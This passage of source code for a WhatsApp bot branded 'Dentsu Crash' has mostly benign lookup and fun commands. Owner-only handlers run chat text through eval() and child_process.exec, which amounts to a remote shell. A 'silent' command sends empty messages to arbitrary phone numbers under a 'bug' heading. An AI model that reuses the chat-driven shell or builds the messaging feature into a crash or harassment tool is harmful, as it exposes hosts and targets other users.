        // distinguer les homonymes sur Wikipédia, il n'apporte rien ici.
        const titre = String(page.title).replace(/\s*\((?:[^)]*film|film)\)$/i, '').trim() || page.title;

        // Résumé coupé à la dernière phrase complète sous 900 caractères,
        // plutôt qu'en plein milieu d'un mot.
        const extrait = String(page.extract);
        let resume = extrait.slice(0, 900);
        if (extrait.length > 900) {
            const fin = Math.max(resume.lastIndexOf('. '), resume.lastIndexOf('! '), resume.lastIndexOf('? '));
            if (fin > 400) resume = resume.slice(0, fin + 1);
        }

        const lines = [`🎬 *${titre}*`];
        if (page.description) lines.push(`_${page.description}_`);
        lines.push('', resume);
        if (page.content_urls?.desktop?.page) lines.push('', `🔗 ${page.content_urls.desktop.page}`);
        const caption = lines.join('\n');

        const poster = page.thumbnail?.source || page.originalimage?.source;
        if (poster) {
            // Affiche envoyée en photo ; si WhatsApp refuse l'URL, texte seul.
            try {
                await waSend({ image: { url: poster }, caption });
            } catch (e) {
                console.log(`movie: affiche refusée (${e?.message || e})`);
                await reply(caption);
            }
        } else {
            await reply(caption);
        }
    } catch (e) { reply(`❌ movie: ${e.message}`); }
}
break;

case 'dictionary': {
    if (!text) return reply(`❌ Example: ${prefix}dictionary hello`);
    try {
        const data = await miniJson(`https://api.dictionaryapi.dev/api/v2/entries/en/${encodeURIComponent(text.split(' ')[0])}`);
        const entry = data?.[0];
        const meaning = entry?.meanings?.[0];
        if (!meaning) throw new Error('word not found');
        const defs = meaning.definitions.slice(0, 3).map((d, i) => `${i + 1}. ${d.definition}`).join('\n');
        await sendCopyable(`📖 *${entry.word}* (${meaning.partOfSpeech})\n\n${defs}`, defs, { label: '📋 COPY DEFINITION' });
    } catch (e) { reply(`❌ dictionary: ${e.message}`); }
}
break;

case 'lyrics': {
    if (!text) return reply(`❌ Example: ${prefix}lyrics artist - title`);
    try {
        // 1) lrclib.net (base libre, sans clé) ; 2) lyrics.ovh en secours.
        let found = '';
        try {
            const list = await miniJson(`https://lrclib.net/api/search?q=${encodeURIComponent(text)}`, { timeout: 25000 });
            const track = (Array.isArray(list) ? list : []).find((t) => t.plainLyrics || t.syncedLyrics);
            if (track) {
                found = track.plainLyrics
                    || String(track.syncedLyrics).replace(/^\[[^\]]*\]\s*/gm, '').replace(/\n{3,}/g, '\n\n');
            }
        } catch (e1) {
            console.log(`lyrics: lrclib KO (${e1?.message || e1})`);
        }
        if (!found) {
            const [artist, title] = String(text).includes('-')
                ? String(text).split('-').map((v) => v.trim())
                : ['', String(text)];
            const data = await miniJson(`https://api.lyrics.ovh/v1/${encodeURIComponent(artist)}/${encodeURIComponent(title)}`, { timeout: 25000 });
            found = data.lyrics || '';
        }
        if (!found) throw new Error('lyrics not found');
        reply(`🎤 *${text}*\n\n${found.slice(0, 3000)}`);
    } catch (e) { reply(`❌ lyrics: ${e.message}`); }
}
break;

case 'book': {
    if (!text) return reply(`❌ Example: ${prefix}book harry potter`);
    try {
        const data = await miniJson(`https://openlibrary.org/search.json?q=${encodeURIComponent(text)}&limit=3`);
        const docs = data.docs || [];
        if (!docs.length) throw new Error('no book found');
        reply(`📚 *Results for "${text}"*\n\n` + docs.map((d, i) =>
            `${i + 1}. ${d.title}${d.author_name ? ` — ${d.author_name[0]}` : ''}${d.first_publish_year ? ` (${d.first_publish_year})` : ''}`).join('\n'));
    } catch (e) { reply(`❌ book: ${e.message}`); }
}
break;

case 'recipe': {
    if (!text) return reply(`❌ Example: ${prefix}recipe chicken`);
    try {
        const data = await miniJson(`https://www.themealdb.com/api/json/v1/1/search.php?s=${encodeURIComponent(text)}`);
        const meal = data.meals?.[0];
        if (!meal) throw new Error('no recipe found');
        const ingredients = [];
        for (let i = 1; i <= 20; i++) {
            const name = meal[`strIngredient${i}`];
            if (name && name.trim()) ingredients.push(`• ${name} — ${meal[`strMeasure${i}`] || ''}`);
        }
        reply(`🍽 *${meal.strMeal}* (${meal.strArea})\n\n${ingredients.slice(0, 12).join('\n')}\n\n📝 ${String(meal.strInstructions || '').slice(0, 700)}`);
    } catch (e) { reply(`❌ recipe: ${e.message}`); }
}
break;

case 'remind': {
    const minutes = parseInt(args[0], 10);
    const what = args.slice(1).join(' ');
    if (!minutes || !what) return reply(`❌ Example: ${prefix}remind 10 drink water`);
    if (minutes > 1440) return reply('❌ Maximum: 1440 minutes (24 h).');
    reply(`⏰ Reminder in *${minutes} min*: ${what}`);
    setTimeout(() => {
        sendMessage(from, { text: `⏰ *Reminder:* ${what}` }, {}).catch(() => {});
    }, minutes * 60000);
}
break;

case 'translate': {
    const raw = String(text || '');
    if (!raw) return reply(`❌ Example: ${prefix}translate en|fr your text`);
    const [maybeLang, ...rest] = raw.split(' ');
    // Accepte `.translate fr bonjour` et `.translate en|fr hello` : seule la
    // langue d'arrivée compte (celle qui suit le « | » quand il y en a un).
    const langMatch = /^([a-z]{2})(?:\|([a-z]{2}))?$/i.exec(maybeLang || '');
    const target = langMatch ? (langMatch[2] || langMatch[1]).toLowerCase() : 'en';
    const content = langMatch ? rest.join(' ') : raw;
    if (!content.trim()) return reply(`❌ Example: ${prefix}translate en|fr your text`);
    try {
        // 1) Google (gtx) ; 2) MyMemory, qui exige une langue source :
        //    on devine « fr » vers l'anglais et « en » pour le reste.
        let translated = '';
        try {
            const data = await miniJson(`https://translate.googleapis.com/translate_a/single?client=gtx&sl=auto&tl=${target}&dt=t&q=${encodeURIComponent(content)}`, { timeout: 20000 });
            translated = (data?.[0] || []).map((part) => part?.[0] || '').join('');
        } catch (e1) {
            console.log(`translate: Google KO (${e1?.message || e1})`);
        }
        if (!translated) {
            const source = target === 'en' ? 'fr' : 'en';
            const data = await miniJson(`https://api.mymemory.translated.net/get?q=${encodeURIComponent(content)}&langpair=${source}|${target}`, { timeout: 25000 });
            const out = data?.responseData?.translatedText || '';
            if (!out || /INVALID|MYMEMORY WARNING/i.test(out)) throw new Error('translation service is busy');
            translated = out;
        }
        const out = translated || content;
        await sendCopyable(`🌍 *${target.toUpperCase()}*\n\n${out}`, out, { label: '📋 COPY TEXT' });
    } catch (e) { reply(`❌ translate: ${e.message}`); }
}
break;

// ═══════════════════════════════════════════════════════════════
//  COMPLIMENT MENU
// ═══════════════════════════════════════════════════════════════
// Tout le contenu est écrit ici, en local : aucune API, donc ces commandes
// répondent même quand le réseau tombe. Si une personne est mentionnée (ou
// citée), elle est reprise en mention dans le message.
case 'compliment': {
    const lines = [
        'You make ordinary days feel like a celebration. ✨',
        'Your energy is the best part of every conversation. 💫',
        'You are far more capable than you think. 🌟',
        'Talking to you makes the whole group brighter. ☀️',
        'You have a genuinely kind heart. 💚',
        'Your ideas are worth listening to — always. 🎯',
    ];
    const jid = targetJid();
    if (!jid) { reply(`💌 *Compliment*\n\n${miniPick(lines)}`); break; }
    await sendMessage(m.chat, {
        text: `💌 *Compliment*\n\n@${jid.split('@')[0]}\n${miniPick(lines)}`,
        mentions: [jid],
    }, {});
}
break;

case 'praise': {
    const lines = [
        'You handle things quietly, and that is a rare strength. 🙌',
        'People feel calmer when you are around — that is a gift. 🫶',
        'You keep showing up, even on the hard days. Respect. 💪',
        'Your patience is doing more good than you realise. 🌿',
        'You are the kind of person others quietly count on. ⭐',
        'Whatever you are building, keep going: it shows. 🚀',
    ];
    const jid = targetJid();
    if (!jid) { reply(`🌟 *Praise*\n\n${miniPick(lines)}`); break; }
    await sendMessage(m.chat, {
        text: `🌟 *Praise*\n\n@${jid.split('@')[0]}\n${miniPick(lines)}`,
        mentions: [jid],
    }, {});
}
break;

case 'flirt': {
    const lines = [
        'If being charming were a job, you would be overqualified. 😌',
        'I was going to say something clever, then you spoke first. 🫠',
        'You have the kind of smile that ruins a good argument. 😄',
        'Careful — you are becoming someone’s favourite notification. 📱',
        'You do not need a filter, and that is unfair to the rest of us. ✨',
        'Some people light up a room. You light up the whole chat. 🔥',
    ];
    const jid = targetJid();
    if (!jid) { reply(`😏 *Flirt*\n\n${miniPick(lines)}`); break; }
    await sendMessage(m.chat, {
        text: `😏 *Flirt*\n\n@${jid.split('@')[0]}\n${miniPick(lines)}`,
        mentions: [jid],
    }, {});
}
break;

case 'pickupline': {
    const lines = [
        'Are you a Wi-Fi signal? Because I feel a strong connection. 📶',
        'Do you have a map? I keep getting lost in this conversation. 🗺️',
        'You must be a keyboard, because you are exactly my type. ⌨️',
        'Are you a charger? Because my day just went from 1% to full. 🔋',
        'If you were a bug, I would fix you instead of reporting you. 🐞',
        'You are like a good update: unexpected, and suddenly everything works. ⚙️',
    ];
    reply(`💬 *Pickup line*\n\n${miniPick(lines)}`);
}
break;

case 'lovequote': {
    const quotes = [
        ['You know you are in love when you cannot sleep because reality is finally better than your dreams.', 'Dr. Seuss'],
        ['We are most alive when we are in love.', 'John Updike'],
        ['In love, one and one are one.', 'Jean-Paul Sartre'],
        ['Love is not something you find. Love is something that finds you.', 'Loretta Young'],
        ['Where there is love there is life.', 'Mahatma Gandhi'],
        ['The best thing to hold onto in life is each other.', 'Audrey Hepburn'],
        ['To love is to burn, to be on fire.', 'Jane Austen'],
    ];
    const [line, author] = miniPick(quotes);
    reply(`💞 *Love quote*\n\n“${line}”\n\n— ${author}`);
}
break;

case 'hug': {
    const lines = [
        'sends a long, quiet hug. Everything can wait five minutes. 🫂',
        'hugs you tight — you have earned it today. 🤗',
        'wraps you in the softest hug and steals none of your snacks. 🍫',
        'sends a hug with a warm blanket and zero notifications. 🧣',
        'hugs you, then lets you pick the playlist. 🎧',
    ];
    const jid = targetJid();
    const giver = String(sender || '').split('@')[0];
    const line = miniPick(lines);
    if (!jid) { reply(`🤗 *Hug*\n\nThe bot ${line}`); break; }
    await sendMessage(m.chat, {
        text: `🤗 *Hug*\n\n@${giver} ${miniPick(lines)}\n\n@${jid.split('@')[0]}`,
        mentions: [sender, jid].filter(Boolean),
    }, {});
}
break;

// ═══════════════════════════════════════════════════════════════
//  TOOLS MENU
// ═══════════════════════════════════════════════════════════════
case 'help': {
    reply(`🩸 *HELP*\n\nSend ${prefix}menu to open the menu.\nAll commands: ${prefix}allmenu\nSection: ${prefix}groupmenu, ${prefix}toolmenu…`);
}
break;

case 'infobot': {
    const menuLib = require('./lib/menu');
    reply([
        menuLib.buildHeader({ pushName: m.pushName }),
        '',
        `📦 *${menuLib.MENU_COMMANDS.size} menu commands*`,
        `⏱ Uptime: ${miniRuntime(process.uptime())}`,
        `🖥 Node ${process.version}`,
        `🌐 ${menuLib.WEBSITE_URL}`,
    ].join('\n'));
}
break;

// 🔹 Anti-Link
case "antilink": {
    if (!isAdmins && !guardOwner()) return
    if (!args[0]) return reply("Usage: .antilink on/off");
    if (!m.isGroup) return reply("This command only works in groups.");

    if (args[0].toLowerCase() === "on") {
        setSetting(m.chat, "antilink", true);
        reply("🛡️ Anti-link enabled for this group.");
    } else if (args[0].toLowerCase() === "off") {
        setSetting(m.chat, "antilink", false);
        reply("🚫 Anti-link disabled for this group.");
    } else reply("Usage: .antilink on/off");
}
break;

// connexion depuis WhatsAp 

// `.pair` / `.bot` / `.connect` : jumeler un AUTRE numéro depuis WhatsApp.
//
// Avant, trois choses cassaient :
//   1. le numéro partait au jumelage sous forme de JID
//      (« 242…@s.whatsapp.net ») au lieu de chiffres ;
//   2. le code était lu au bout de 4 s fixes. Si WhatsApp répondait plus tard,
//      le fichier n'existait pas encore : aucune réponse, ou une erreur ;
//   3. le code partait deux fois (carte + texte), dont une version impossible
//      à copier d'un appui.
// Maintenant : numéro nettoyé, attente réelle du code (30 s), et UN seul
// message dont le code se copie avec le bouton « 📋 COPY CODE ».
case 'connect':
case 'bot':
case 'pair': {
  await sendMessage(m.chat, { react: { text: '🦠', key: m.key } }).catch(() => {});

  const saisie = String(text || '').split('|')[0];
  const brut = m.mentionedJid?.[0] || m.quoted?.sender || saisie;
  const numero = String(brut || '').replace(/[^0-9]/g, '');

  if (!numero || numero.length < 8) {
    return reply(`*Format non reconnu.*\nExemple : ${prefix}${command} 242xxxxxxx`);
  }
  // `botNumber` est un JID complet (« 243…:9@s.whatsapp.net ») : on ne garde
  // que la partie numéro, sinon la comparaison ne matchait jamais.
  const numeroDuBot = String(botNumber).split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
  if (numero === numeroDuBot) {
    return reply('❌ Ce numéro est déjà celui du bot.');
  }

  // Le numéro doit exister chez WhatsApp (sinon le code ne partira jamais).
  try {
    const contactInfo = await rich.onWhatsApp(`${numero}@s.whatsapp.net`);
    if (!contactInfo?.length) return reply('❌ Ce numéro n’est pas inscrit sur WhatsApp.');
  } catch (e) {
    console.log(`pair: vérification du numéro impossible (${e?.message || e})`);
  }

  // `startpairing` veut des chiffres : il s'en sert pour nommer le dossier de
  // session et pour enregistrer le bot dans la liste persistée.
  const startpairing = require('./pair.js');
  try {
    await startpairing(numero);
  } catch (e) {
    return reply(`❌ pair : ${e.message}`);
  }

  // Le code est écrit par pair.js dès que WhatsApp répond. On attend qu'il
  // arrive au lieu de lire un fichier qui n'existe pas encore.
  const { PAIRING_FILE } = require('./lib/paths');
  let code = null;
  for (let i = 0; i < 30 && !code; i++) {
    await sleep(1000);
    try {
      const contenu = JSON.parse(fs.readFileSync(PAIRING_FILE, 'utf8') || '{}');
      const pourCeNumero = String(contenu.number || '').replace(/[^0-9]/g, '') === numero;
      if (pourCeNumero && contenu.code) code = String(contenu.code);
    } catch (_) { /* fichier pas encore écrit */ }
  }

  if (!code) {
    return reply(
      `⏳ WhatsApp n'a pas encore renvoyé de code.\n` +
      `Relance ${prefix}${command} ${numero} dans un instant, ou passe par dentsu-mini-bot.pages.dev`
    );
  }

  // Une seule carte : le code en clair ET derrière le bouton de copie.
  const notice = [
    '🔑 *Code de connexion*',
    '',
    `📱 Numéro : +${numero}`,
    `🔐 Code : *${code}*`,
    '',
    'WhatsApp → *Appareils connectés* → *Lier un appareil*',
    '→ *Lier avec un numéro de téléphone*',
    '',
    'Appuie sur le bouton ci-dessous pour copier le code.',
  ].join('\n');
  await sendCopyable(notice, code, { label: '📋 COPY CODE' });
}
break;

case 'photoai': {
    if (!text) return reply(`Example: ${prefix + command} sunset over the ocean`);
    try {
        const url = `https://image.pollinations.ai/prompt/${encodeURIComponent(text)}?width=512&height=512&nologo=true`;
        await sendMessage(m.chat, { image: { url }, caption: `🎨 *Photo AI*\nPrompt: ${text}` }, {});
    } catch (e) { reply(`Photo AI Error: ${e.message}`); }
}
break;

case 'addown':
case 'addprem': {
    if (!guardOwner()) return
    const user = m.mentionedJid[0] || m.quoted?.sender || text.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
    // .addown alimente owner.json, .addprem alimente premium.json : deux droits distincts.
    const file = command === 'addown' ? './allfunc/owner.json' : './allfunc/premium.json';
    const sudo = JSON.parse(fs.readFileSync(file));
    const num = user.replace('@s.whatsapp.net', '');
    if (!sudo.includes(num)) {
        sudo.push(num);
        fs.writeFileSync(file, JSON.stringify(sudo, null, 2));
        reply(`*✅ @${num} was added to the ${command === 'addown' ? 'owner' : 'premium'} list!*`);
    } else {
        reply(`⚠️ @${num} is already in the list!`);
    }
}
break;

case 'delown':
case 'delprem': {
    if (!guardOwner()) return
    const user = m.mentionedJid[0] || m.quoted?.sender || text.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
    const file = command === 'delown' ? './allfunc/owner.json' : './allfunc/premium.json';
    let sudo = JSON.parse(fs.readFileSync(file));
    const num = user.replace('@s.whatsapp.net', '');
    sudo = sudo.filter(v => v !== num);
    fs.writeFileSync(file, JSON.stringify(sudo, null, 2));
    reply(`*✅ @${num} was removed from the ${command === 'delown' ? 'owner' : 'premium'} list!*`);
}
break;


// public ou privé 

case "public": {
    if (!guardOwner()) return
    setSetting("bot", "mode", "public");
    try { fs.writeFileSync('./allfunc/mode.json', JSON.stringify({ mode: 'public' })); } catch (_) {}
    rich.public = true;
    reply("✅   Dentsu Crash - V17.84 *PUBLIC mode enabled*.");
}
break;

case "private":
case "self": {
    if (!guardOwner()) return
    setSetting("bot", "mode", "self");
    try { fs.writeFileSync('./allfunc/mode.json', JSON.stringify({ mode: 'self' })); } catch (_) {}
    rich.public = false;
    reply("🔒   Dentsu Crash - V17.84 *PRIVATE mode enabled*.");
}
break;

// Préfixe des commandes : .setprefix !  (1 à 3 symboles)
case "setprefix": {
    if (!guardOwner()) return
    const value = (args[0] || '').trim();
    if (!value) return reply(`Usage: *${prefix}setprefix !*\nCurrent prefix: *${prefix}*`);
    if (!/^[^\w\s]{1,3}$/.test(value)) return reply("The prefix must be 1 to 3 symbols (e.g. ! # $ /).");
    try {
        fs.writeFileSync('./allfunc/prefix.json', JSON.stringify({ prefix: value }, null, 2));
    } catch (e) {
        return reply(`Could not save the prefix: ${e.message}`);
    }
    reply(`✅ Prefix changed: *${value}*\nRestart the bot to apply it everywhere (buttons keep the dot).`);
}
break;

// tag ou hidetag mode 

case "tag": 
case "hidetag": {
  if (!guardOwner()) return
  const groupMetadata = await rich.groupMetadata(m.chat);
  const participants = groupMetadata.participants;
  
  sendMessage(m.chat, {
    text: q || '',
    mentions: participants.map(a => a.id)
  }, {});
}
break;

// isch

case "cekidch": 
case 'idch': {
if (!text) return reply("Example: .idch channel_link")
if (!text.includes("https://whatsapp.com/channel/")) return reply("Invalid channel link.")
const invite = text.split('https://whatsapp.com/channel/')[1].split(/[^A-Za-z0-9_-]/)[0]
let res
try {
  res = await rich.newsletterMetadata("invite", invite)
} catch (e) {
  return reply(`❌ Could not read this channel : ${e?.message || 'unknown error'}`)
}
const channelId = String(res?.id || '').trim()
const teks = `*ID :* ${channelId || '—'}
*Name :* ${res?.name || '—'}
*Follower:* ${res?.subscribers ?? '—'}
*Status :* ${res?.state || '—'}
*Verified :* ${res?.verification == "VERIFIED" ? "Verified" : "No"}`
// Bouton du bas : un appui copie l'ID dans le presse-papiers, plus besoin de
// le sélectionner ni de le recopier à la main.
await sendCopyable(teks, channelId, { label: '📋 𝗖𝗢𝗣𝗬 𝗜𝗗𝗖𝗛' })
}
    break;
    
    // ▫️ /sandsummer - Write in sand summer beach
case "logo": {
    if (args.length < 1) {
        return sendMessage(from, { text: "❌ Please provide text!\nExample: .logo Natsu Tech " }, {});
    }
    let text = args.join(" ");
    try {
        let url = `https://apis.prexzyvilla.site/sandsummer?text=${encodeURIComponent(text)}`;
        await sendMessage(from, { image: { url }, caption: `🏝️ Sand logo Text Generated for: ${text}` }, {});
    } catch (e) {
        console.error(e);
        await sendMessage(from, { text: "⚠️ Error generating Sand logo Text." }, {});
    }
}
break;

    
    // 🔹 Owner case
case 'owner': {
   let vcard = `BEGIN:VCARD\nVERSION:3.0\nFN:My Owner\nTEL;type=CELL;type=VOICE;waid=+242053323191:+242053323191\nEND:VCARD`
   await sendMessage(m.chat, { contacts: { displayName: "Owner", contacts: [{ vcard }] }}, {})
}
break;

// ═══════════════════════════════════════════════════════════
//  CASE SILENT — bulle vide, rien de destructif
//  N'envoie aucun texte visible : le destinataire voit seulement
//  qu'il a reçu quelque chose. Une seule bulle légère.
// ═══════════════════════════════════════════════════════════

case "silent": {
  const raw = (args[0] || "").replace(/[^0-9]/g, "")
  if (raw.length < 8) {
    return reply(`* Wrong Format ❌*\nExample : ${command} 242xxxxxx`)
  }
  const target = raw + "@s.whatsapp.net"

  // Anti-spam : un envoi toutes les 20 s vers le même numéro, 3 au total.
  const now = Date.now()
  const seen = silentSent.get(target) || { at: 0, count: 0 }
  if (now - seen.at < SILENT_COOLDOWN_MS) {
    const wait = Math.ceil((SILENT_COOLDOWN_MS - (now - seen.at)) / 1000)
    return reply(`⏳ Please wait ${wait}s before sending to ${raw} again.`)
  }
  if (seen.count >= SILENT_MAX_PER_TARGET) {
    return reply(`⚠️ ${raw} already received ${seen.count} silent messages.\nI stop here, this command must stay harmless.`)
  }

  // 1 par défaut, jamais plus de 3, quoi que l'utilisateur tape.
  const asked = Math.floor(Number(args[1] || 1))
  const count = Math.min(Math.max(Number.isFinite(asked) ? asked : 1, 1), SILENT_MAX_BURST)

  await reply(`╭─────────────────❍
│  _S҇i҇l҇e҇n҇t҇ M҇o҇d҇e҇ 🩸..._
╰─────────────────❍

  ⃟𝗗𝗲𝗻𝘁𝘀𝘂𝗖𝗿𝗮𝘀𝗵𝗲𝗿⃝♞ 🍷`)

  let sent = 0
  let fails = 0
  let firstError = ""
  for (let i = 0; i < count; i++) {
    const envoi = await VsxSilentMessage(rich, target)
    if (envoi && envoi.ok) sent++
    else {
      fails++
      if (!firstError) firstError = envoi.error || "unknown error"
      console.log(`silent: message ${i + 1}/${count} refusé -`, envoi?.error)
    }
    if (i + 1 < count) await sleep(1200)
  }

  silentSent.set(target, { at: Date.now(), count: seen.count + sent })

  if (sent === 0) {
    await reply(`⚠️ Nothing sent to ${raw}.\nReason : the server refused all ${fails} attempt(s).`)
  } else {
    await reply(`✅ ${sent} empty message(s) sent to ${raw}.\nNo text, no media, no file: nothing heavy for the phone.`)
  }
  await doneress()
}
break;

// ═══════════════════════════════════════════════════════════
//  BUG GÉNÉRIQUE  —  .machin
// ═══════════════════════════════════════════════════════════

default:
if (body.startsWith('<')) {
if (!guardOwner()) return;
function Return(sul) {
const sat = JSON.stringify(sul, null, 2)
let bang = util.format(sat)
if (sat == undefined) {
bang = util.format(sul)}
return reply(bang)}
try {
reply(util.format(eval(`(async () => { return ${body.slice(3)} })()`)))
} catch (e) {
reply(String(e))}}
if (body.startsWith('>')) {
if (!guardOwner()) return;
try {
let evaled = await eval(body.slice(2))
if (typeof evaled !== 'string') evaled = require('util').inspect(evaled)
await reply(evaled)
} catch (err) {
await reply(String(err))
}
}
if (body.startsWith('®')) {
if (!guardOwner()) return;
require("child_process").exec(body.slice(2), (err, stdout) => {
if (err) return reply(`${err}`)
if (stdout) return reply(stdout)
})
}
}
} catch (err) {
console.log(require("util").format(err));
}
}
let file = require.resolve(__filename)
require('fs').watchFile(file, () => {
require('fs').unwatchFile(file)
console.log('\x1b[0;32m'+__filename+' \x1b[1;32mupdated!\x1b[0m')
delete require.cache[file]
require(file)
})
